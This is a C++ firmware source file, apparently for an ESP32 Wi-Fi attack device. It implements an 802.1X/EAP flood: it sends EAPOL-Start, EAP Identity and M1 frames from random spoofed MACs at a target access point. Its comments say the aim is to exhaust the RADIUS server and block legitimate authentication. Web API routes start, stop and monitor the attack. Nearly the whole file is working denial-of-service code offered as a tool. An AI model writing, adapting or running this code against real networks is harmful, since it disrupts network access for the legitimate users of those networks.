// eap_flood.cpp — EAP flood (ADR-009 translation unit).
#include "eap_flood.h"
#include "auth_manager.h"
#include "input_validator.h"
#include <WiFi.h>
#include <esp_wifi.h>
#include "radio_tx.h"  // phantom_safe_tx — enforced rate-limited TX
#include "frames.h"
#include "module.h"
#include "safety.h"

// WPA Enterprise (802.1X) state machine exhaustion.
// Sends EAPOL-Start + EAP Identity Response from random MACs.
// Floods the RADIUS server / AP state machine, preventing legitimate auth.
// Also supports EAP-M1 flood to confuse PEAP/TTLS/EAP-TLS sequences.
static bool eap_running = false;
static uint8_t eap_bssid[6] = {};
static uint8_t eap_ch = 6;
static uint8_t eap_mode = 0;  // 0=eapol-start, 1=eap-identity, 2=M1 flood, 3=all
static volatile uint32_t eap_sent = 0;
static TaskHandle_t eap_task = nullptr;

static void eap_run(void *) {
  uint8_t f[132];  // f_eapolM1 returns 131
  uint8_t sta[6];
  eap_sent = 0;
  while (eap_running) {
    if (!safety_rate_ok(1)) {
      vTaskDelay(pdMS_TO_TICKS(50));
      continue;
    }
    for (int k = 0; k < 6; k++)
      sta[k] = esp_random() & 0xFF;
    sta[0] = (sta[0] & 0xFE) | 0x02;
    size_t n = 0;
    switch (eap_mode) {
      case 0:
        n = f_eapolStart(f, sta, eap_bssid);
        phantom_safe_tx(WIFI_IF_AP, f, n, false);
        eap_sent++;
        break;
      case 1:
        n = f_eapIdentity(f, sta, eap_bssid);
        phantom_safe_tx(WIFI_IF_AP, f, n, false);
        eap_sent++;
        break;
      case 2:
        n = f_eapolM1(f, sta, eap_bssid);
        phantom_safe_tx(WIFI_IF_AP, f, n, false);
        eap_sent++;
        break;
      default:
        n = f_eapolStart(f, sta, eap_bssid);
        phantom_safe_tx(WIFI_IF_AP, f, n, false);
        eap_sent++;
        n = f_eapIdentity(f, sta, eap_bssid);
        phantom_safe_tx(WIFI_IF_AP, f, n, false);
        eap_sent++;
        n = f_eapolM1(f, sta, eap_bssid);
        phantom_safe_tx(WIFI_IF_AP, f, n, false);
        eap_sent++;
        break;
    }
    vTaskDelay(pdMS_TO_TICKS(5));
  }
  eap_task = nullptr;
  vTaskDelete(nullptr);
}

bool eap_start(const String &q) {
  int i;
  String bs, ch, mo;
  if ((i = q.indexOf("bssid=")) >= 0) {
    int e = q.indexOf('&', i);
    bs = q.substring(i + 6, e < 0 ? q.length() : e);
  }
  if ((i = q.indexOf("ch=")) >= 0) {
    int e = q.indexOf('&', i);
    ch = q.substring(i + 3, e < 0 ? q.length() : e);
  }
  if ((i = q.indexOf("mode=")) >= 0) {
    int e = q.indexOf('&', i);
    mo = q.substring(i + 5, e < 0 ? q.length() : e);
  }
  if (bs.length() != 17)
    return false;
  iv_parse_mac(bs.c_str(), eap_bssid);
  eap_ch = ch.toInt();
  if (!eap_ch)
    eap_ch = 6;
  if (mo == "identity")
    eap_mode = 1;
  else if (mo == "m1")
    eap_mode = 2;
  else if (mo == "all")
    eap_mode = 3;
  else
    eap_mode = 0;
  esp_wifi_set_channel(eap_ch, WIFI_SECOND_CHAN_NONE);
  eap_running = true;
  xTaskCreate(eap_run, "eap_run", 4096, nullptr, 5, &eap_task);
  return true;
}
void eap_stop() {
  eap_running = false;
}
void eap_routes() {
  extern WebServer server;
  server.on("/api/eapflood/start", HTTP_POST, []() {
    if (!auth_check_post())
      return;
    String q;
    for (int i = 0; i < server.args(); i++) {
      if (i)
        q += '&';
      q += server.argName(i) + '=' + server.arg(i);
    }
    bool ok = tool_start("eapflood", q);
    server.send(200, "application/json", ok ? "{\"ok\":1}" : "{\"ok\":0,\"err\":\"busy\"}");
  });
  server.on("/api/eapflood/stop", HTTP_POST, []() {
    if (!auth_check_post())
      return;
    tool_stop("eapflood");
    server.send(200, "application/json", "{\"ok\":1}");
  });
  server.on("/api/eapflood/status", HTTP_GET, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    server.send(200, "application/json",
                "{\"running\":" + String(eap_running ? 1 : 0) + ",\"sent\":" + String(eap_sent) +
                    ",\"msg\":\"" + String(eap_sent) + " EAP frames sent\"}");
  });
}
